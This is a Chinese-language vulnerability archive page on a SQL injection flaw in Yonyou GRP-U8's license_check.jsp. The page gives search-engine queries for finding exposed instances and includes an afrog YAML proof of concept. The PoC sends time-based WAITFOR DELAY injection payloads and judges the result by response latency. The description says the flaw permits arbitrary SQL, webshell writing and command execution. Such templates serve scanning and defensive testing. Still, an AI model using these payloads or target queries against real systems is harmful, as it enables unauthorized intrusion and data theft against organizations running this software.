---
title: 'yonyou-grp-u8-license-check-sqli: 用友GRP-U8 license_check.jsp 存在sql注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-license-check-sqli.yaml
biupoc_url: https://poc.biu.life/ti/xKa_UPF42uTMkktk_-8WMAuBPYkVHncnPcYuTg1h28tDjyVNUBfiMkDJva8D-5bqnA2xGL2FDS9H7zRplOpHFuHOaa3SNwmjsLFYa3hpFHxjOE9pa4ktbTI-76eMWoJ0eOsSwiUS-w
references:
- https://www.cnblogs.com/pursue-security/p/17793734.html
- https://www.mhtsec.com/347/
- https://cn-sec.com/archives/2147997.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E7%94%A8%E5%8F%8B%20GRP%20U8%20license_check.jsp%20%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://www.secrss.com/articles/59147
- https://stack.chaitin.com/techblog/detail/157
---

# yonyou-grp-u8-license-check-sqli: 用友GRP-U8 license_check.jsp 存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xKa_UPF42uTMkktk_-8WMAuBPYkVHncnPcYuTg1h28tDjyVNUBfiMkDJva8D-5bqnA2xGL2FDS9H7zRplOpHFuHOaa3SNwmjsLFYa3hpFHxjOE9pa4ktbTI-76eMWoJ0eOsSwiUS-w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 GRP-U8 license_check.jsp 存在sql注入，攻击者可利用该漏洞执行任意SQL语句，如查询数据、下载数据、写入webshell、执行系统命令以及绕过登录限制等。Fofa: app="用友-GRP-U8"Hunter: app.name="用友GRP-U8 OA"ZoomEye: app:"用友GRP-U8"

## PoC

```yaml
id: yonyou-grp-u8-license-check-sqli

info:
  name: 用友GRP-U8 license_check.jsp 存在sql注入漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |
    用友 GRP-U8 license_check.jsp 存在sql注入，攻击者可利用该漏洞执行任意SQL语句，如查询数据、下载数据、写入webshell、执行系统命令以及绕过登录限制等。
    Fofa: app="用友-GRP-U8"
    Hunter: app.name="用友GRP-U8 OA"
    ZoomEye: app:"用友GRP-U8"
  reference:
    - https://mp.weixin.qq.com/s/7apjiTP4aNT7E2BUgvb7EQ
  tags: yonyou,u8,sqli
  created: 2023/12/10

rules:
  r0:
    request:
      method: GET
      path: /u8qx/license_check.jsp?kjnd=1';WAITFOR DELAY '0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: GET
      path: /u8qx/license_check.jsp?kjnd=1';WAITFOR DELAY '0:0:6'--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
  r2:
    request:
      method: GET
      path: /u8qx/license_check.jsp?kjnd=1';WAITFOR DELAY '0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r3:
    request:
      method: GET
      path: /u8qx/license_check.jsp?kjnd=1';WAITFOR DELAY '0:0:6'--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-license-check-sqli-用友grp-u8-license-check-jsp-存在sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-grp-u8-license-check-sqli-用友grp-u8-license-check-jsp-存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-license-check-sqli.yaml
- https://www.cnblogs.com/pursue-security/p/17793734.html
- https://www.mhtsec.com/347/
- https://cn-sec.com/archives/2147997.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E7%94%A8%E5%8F%8B%20GRP%20U8%20license_check.jsp%20%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://www.secrss.com/articles/59147
- https://stack.chaitin.com/techblog/detail/157
